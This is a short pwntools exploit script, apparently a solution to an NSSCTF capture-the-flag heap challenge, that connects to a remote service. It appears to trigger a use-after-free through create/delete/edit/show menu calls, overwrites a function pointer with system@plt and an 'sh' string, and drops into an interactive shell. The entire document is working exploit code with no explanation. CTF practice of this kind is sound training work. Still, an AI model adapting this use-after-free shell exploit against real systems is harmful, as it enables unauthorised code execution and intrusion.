from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '22817')

system_plt = 0x80484E0

def create():
    p.sendlineafter(b':', b'1')

def edit(idx, content):
    p.sendlineafter(b':', b'2')
    p.sendlineafter(b'Input page', idx)
    p.sendlineafter(b'Input your strings', content)

def del_(idx):
    p.sendlineafter(b':', b'3')
    p.sendlineafter(b'Input page', idx)

def show(idx):
    p.sendlineafter(b':', b'4')
    p.sendlineafter(b'Input page', idx)

payload = b'sh\x00\x00' + p32(system_plt)

create()
del_(b'0')
create()
edit(b'1', payload)
show(b'0')

p.interactive()